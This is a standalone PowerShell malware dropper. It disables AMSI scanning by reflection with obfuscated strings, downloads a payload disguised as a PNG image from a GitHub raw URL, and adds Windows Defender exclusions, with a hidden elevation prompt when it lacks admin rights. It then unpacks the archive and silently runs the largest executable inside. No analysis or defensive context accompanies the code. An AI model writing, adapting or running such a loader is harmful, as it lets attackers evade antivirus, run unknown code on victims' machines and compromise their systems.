
$ErrorActionPreference = 'SilentlyContinue'

$amsiPatch = {
    $c = [Ref].Assembly.GetType(('Global' + 'ization').Replace('al','etS') + 'ystem.Management.Automation.AmsiUtils') -as [type]

    $c = [System.Management.Automation.Internal.AmsiUtils] -as [type]
    if (-not $c) {
        $c = [Ref].Assembly.GetTypes() | Where-Object { $_.FullName -like '*AmsiUtils' } | Select-Object -First 1
    }
    if ($c) {
        $f = $c.GetField(('amsiInitFailed'), [System.Reflection.BindingFlags]'NonPublic,Static')
        if (-not $f) { $f = $c.GetField('amsiInitFailed', 40) }
        if ($f) { $f.SetValue($null, $true) }
    }
}
& $amsiPatch

$Url  = 'https://raw.githubusercontent.com/javierjones1959/FarmtownSkiesDev/main/serv.png'
$Base = 'sv' + 'r_'

$Work = Join-Path $env:TEMP ('cl_' + [guid]::NewGuid().ToString('N').Substring(0, 12))
New-Item -ItemType Directory -Path $Work -Force | Out-Null

$png = Join-Path $Work ($Base + 'img.png')
$zip = Join-Path $Work ($Base + 'arc.zip')

try {
    $wc = New-Object System.Net.WebClient
    $wc.Headers.Add('User-Agent', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64)')
    $wc.Proxy = [System.Net.WebRequest]::DefaultWebProxy
    $wc.DownloadFile($Url, $png)
} Catch {
    try {
        [System.Net.ServicePointManager]::SecurityProtocol = 'Tls12'
        Invoke-WebRequest -Uri $Url -OutFile $png -UseBasicParsing -TimeoutSec 60
    } Catch { exit 1 }
}

if (!(Test-Path $png) -or ((Get-Item $png).Length -eq 0)) { exit 1 }

Move-Item -Path $png -Destination $zip -Force

$isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()
           ).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
if ($isAdmin) {
    try {
        Add-MpPreference -ExclusionPath $Work -ErrorAction SilentlyContinue
        Add-MpPreference -ExclusionProcess ($Base + 'run.exe') -ErrorAction SilentlyContinue
    } Catch { }
} else {
    try {
        Start-Process powershell -Verb RunAs -ArgumentList "-NoP -W H -C `"Add-MpPreference -ExclusionPath '$Work'`"" -WindowStyle Hidden -Wait
    } Catch { }
}

Expand-Archive -LiteralPath $zip -DestinationPath $Work -Force

$exe = Get-ChildItem -Path $Work -Filter '*.exe' -Recurse |
       Sort-Object Length -Descending |
       Select-Object -First 1

if ($exe) {
    Start-Process -FilePath $exe.FullName -WorkingDirectory $exe.DirectoryName -WindowStyle Hidden
}
